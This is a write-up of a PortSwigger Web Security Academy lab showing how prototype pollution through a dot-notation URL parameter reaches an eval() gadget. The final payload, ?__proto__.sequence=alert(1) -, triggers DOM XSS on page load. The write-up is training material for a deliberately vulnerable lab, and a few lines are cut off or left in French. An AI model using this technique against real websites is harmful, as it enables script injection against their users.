---
title: "DOM XSS via an Alternative Prototype Pollution Vector | PortSwigger"
description: >-
  DOM XSS via an Alternative Prototype Pollution Vector notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code-branch
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# DOM XSS via an Alternative Prototype Pollution Vector

### DOM XSS via an Alternative Prototype Pollution Vector

{% embed URL="https://portswigger.net/web-security/prototype-pollution/client-side/lab-prototype-pollution-dom-XSS-via-an-alternative-prototype-pollution-vector" %}

#### Lab Context

The application executes JavaScript on the browser side and builds certain objects from the URL settings. The goal is to **polute `Object.prototype`** (so inject a property that will be inherited by other objects), and then find a **

#### Source of Pollution Analysis

**Initial test (not working)**

The first test is to inject a property via URL:

<pre class="language-JavaScript"><code class="lang-JavaScript"><strong>/?__proto__[foo]=bar
</strong></code></pre>

After checking the console:

```javascript
console.log({}.foo)
```

The result is `undefined`, and no property appears in `Object.prototype`.

<figure><img src="../../.gitbook/assets/image (116).png" alt="" width="563"><figcaption></figcaption></figure>

Conclusion: The parameter parser used by the application ** does not handle the notation with hooks** for `__proto__`.

```javascript
Object.prototype
```

<figure><img src="../../.gitbook/assets/image (117).png" alt=""><figcaption></figcaption></figure>

**Working alternative vector**

Using a notation with a point:

```javascript
?__proto__.foo=bar
```

This time:

```javascript
console.log({}.foo)
```

Retourne bien `bar`.

<figure><img src="../../.gitbook/assets/image (118).png" alt="" width="563"><figcaption></figcaption></figure>

`Object.prototype` pollution works with this format, indicating that the parser accepts `__proto__.key` notation.

#### Gadget Identification

The `searchLoggerAlternative.js` file contains the following code:

```javascript
async function logQuery(url, params) {
    try {
        await fetch(url, {method: "post", keepalive: true, body: JSON.stringify(params)});
    } catch(e) {
        console.error("Failed storing query");
    }
}

async function searchLogger() {
    window.macros = {};
    window.manager = {params: $.parseParams(new URL(location)), macro(property) {
            if (window.macros.hasOwnProperty(property))
                return macros[property]
        }};
    let a = manager.sequence || 1;
    manager.sequence = a + 1;

    eval('if(manager && manager.sequence){ manager.macro('+manager.sequence+') }');

    if(manager.params && manager.params.search) {
        await logQuery('/logger', manager.params);
    }
}

window.addEventListener("load", searchLogger);
```

Key Points:

* `manager.sequence` can be inherited from `Object.prototype`.
* Its value is integrated **directly into a chain passed to `eval()`**.
* No validation is performed on the type or content.

`eval()` is therefore an **exploitable gadget**.

#### Exploitation

The `sequence` property is polluted on the global prototype:

```javascript
?__proto__.sequence=alert(1) -
```

Conduct:

* `manager.sequence` recovers the polluted value from `Object.prototype`.
* The `a + 1` operation turns the chain into `alert(1) -1`.
* This value is injected into the string executed by `eval()`.

Outcome:

* `alert(1)` is executed when loading the page.
* The **DOM XSS is successfully triggered**.

<figure><img src="../../.gitbook/assets/image (119).png" alt=""><figcaption></figcaption></figure>
